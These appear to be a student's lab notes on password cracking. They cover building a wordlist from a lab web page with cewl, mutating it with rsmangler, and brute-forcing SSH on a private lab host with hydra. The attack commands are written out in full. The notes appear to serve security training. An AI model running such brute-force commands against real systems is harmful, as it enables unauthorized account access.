**Notes on using CEWL**

* I ran: cewl http://10.0.5.21/bios/frodo -d 1 | grep '[A-Z]' > frodo.small.txt
* cewl ip takes the passwords from frodo, -d 1 ensures it only takes from that specific web url, grep takes all from A-Z and puts it into frodo.small.txt

**Notes on using rsmanglier with parameters**

* I ran: rs mangler --file samwise.small.txt -x 12 -m 9 -p --output samwise.mangled.txt
* rsmangler is a tool used to generate passwords, - x 12 and -m 9 generate words that are 9-12 characters long, and -p adds more combinations, such as numbers, different variations

**Notes on medusa, hydra, ncrack - whatever you used**

* ran the same thing as cupcake: hydra -l username -P name.mangled.txt ssh://10.0.5.21

**Make note of any issues and how they were resolved**

** ran into an issue running the ssh for the final deliverable, but had my username in a text file rather than just username in the command, fixed it by inputing username on the command rather than in a text file

**Reflection**
